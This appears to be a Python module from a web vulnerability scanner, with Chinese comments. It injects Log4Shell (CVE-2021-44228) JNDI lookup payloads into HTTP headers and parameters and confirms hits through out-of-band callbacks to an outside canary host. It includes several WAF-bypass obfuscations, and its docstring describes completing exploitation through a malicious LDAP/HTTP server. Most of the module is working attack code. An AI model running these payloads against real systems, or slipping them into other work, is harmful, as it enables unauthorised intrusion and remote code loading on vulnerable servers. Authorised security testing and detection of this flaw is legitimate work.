"""
Log4Shell (CVE-2021-44228) 检测 / 利用模块（主动，带外确认）
Author: 火柴 | GitHub: huocai250

向常见输入点（参数、User-Agent、X-Forwarded-For、Referer 等）注入 JNDI
查找字符串 ${jndi:ldap://<canary>/...}。若目标使用受影响的 Log4j 记录并解析
该字符串，会向 canary 发起 LDAP/DNS 请求 —— 在你自己控制的 collaborator 上
观测回连即可确认，并用 LDAP 重定向指向你的恶意 LDAP/HTTP 服务完成利用。

v12.2：取消占位域跳过逻辑 —— 无论 canary 是否可回连都照常注入（占位域时仅提示
        无法本机观测），并补充常见 WAF 绕过编码变体。
"""
from core.scanner import BaseScanner
from core.colors import log
from core.version import canary_usable
from utils.http import build_url

# 注入这些请求头（很多应用会把它们写入日志）
HEADERS = ["User-Agent", "X-Forwarded-For", "X-Api-Version", "Referer",
           "X-Forwarded-Host", "True-Client-IP", "Originating-IP"]

# 常被记录的参数名
PARAMS = ["q", "search", "name", "user", "id", "lang", "keyword", "msg"]


def build_payloads(canary: str, path: str = "wvs"):
    """JNDI 标记族：直连 + 常见 WAF/正则绕过写法。

    path 为 OOB 唯一 token 时回连可按 token 归属到本目标/模块。
    """
    c = canary or "oob.canary.example"
    return [
        f"${{jndi:ldap://{c}/{path}}}",
        f"${{jndi:dns://{c}/{path}}}",
        f"${{jndi:rmi://{c}/{path}}}",
        # 大小写/嵌套 lookup 绕过
        f"${{${{lower:j}}ndi:${{lower:l}}dap://{c}/{path}}}",
        # ${::-x} 空字符串技巧
        ("${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://"
         f"{c}/{path}}}"),
        # env 间接引用
        f"${{jndi:${{env:WVS_ALG:-ldap}}://{c}/{path}}}",
    ]


class Log4ShellScanner(BaseScanner):
    name = "log4shell"
    passive = False

    def run(self):
        # v14: 优先用 OOB 信标（--oob-server / --oob-listen），其次才是 --canary
        oob = getattr(self.ctx, "oob", None)
        oob_ok = oob is not None and oob.usable()
        # 每目标唯一 token：远程作子域标签，本地作路径段，
        # 回连只认本 token（路人/其它目标的回连不算数）
        token = oob.register("log4shell", self.target) if oob_ok else ""
        canary = oob.callback_host(token) if oob_ok else self.config.canary
        path = token if (oob_ok and oob.mode == "local") else "wvs"
        usable = canary_usable(canary) or oob_ok
        if not usable:
            log("WARN", f"canary='{canary}' 属于保留/占位域，回连无法在你本地观测；"
                        "仍照常注入 JNDI 标记（--canary 指向自建 collaborator 或 --oob-server 可直接取证）")
        log("INFO", f"Log4Shell/JNDI 注入（canary={canary}）...")

        payloads = build_payloads(canary, path=path)
        sent = 0

        # 1) 注入请求头
        for h in HEADERS:
            for p in payloads:
                if self.get(self.target, headers={h: p}) is not None:
                    sent += 1

        # 2) 注入参数（真实注入点优先，其次常见参数名）
        targets = self.injection_targets(common_params=PARAMS)
        for (url, method, params, pname) in targets:
            for p in payloads[:3]:
                test = dict(params)
                test[pname] = p
                if method == "POST":
                    r = self.post(url, data=test)
                else:
                    r = self.get(build_url(url, test))
                if r is not None:
                    sent += 1

        if not sent:
            log("WARN", "  探测标记未能发出（请求全部被跳过或失败）")
            return

        # 3) 回连取证：有真实信标时轮询一次
        hits = []
        if oob_ok:
            hits = oob.hits(wait=3, token=token)
        if hits:
            first = hits[0]
            self.add("Log4Shell", "CRITICAL",
                     "JNDI 回连确认：目标解析了注入的 JNDI 标记（CVE-2021-44228）",
                     evidence=f"回连 {len(hits)} 次，首条: {str(first)[:160]}",
                     url=self.target, confidence="确认", tag="log4shell:oob")
            log("VULN", f"  收到 {len(hits)} 次 OOB 回连！")
            return

        sev = "MEDIUM" if usable else "INFO"
        self.add("Log4Shell", sev,
                 f"已注入 {sent} 个 JNDI 探测标记（canary={canary}）"
                 + ("；请在 collaborator 查看 LDAP/DNS 回连以确认 CVE-2021-44228"
                    if usable else "；canary 为占位域，无法本机取证，建议改用自建 collaborator"),
                 evidence=f"canary: {canary}\npayloads: {len(payloads)} 种变体",
                 url=self.target, confidence="信息" if not usable else "疑似",
                 tag="log4shell:oob")
        log("INFO", f"  {sent} 个探测标记已注入")
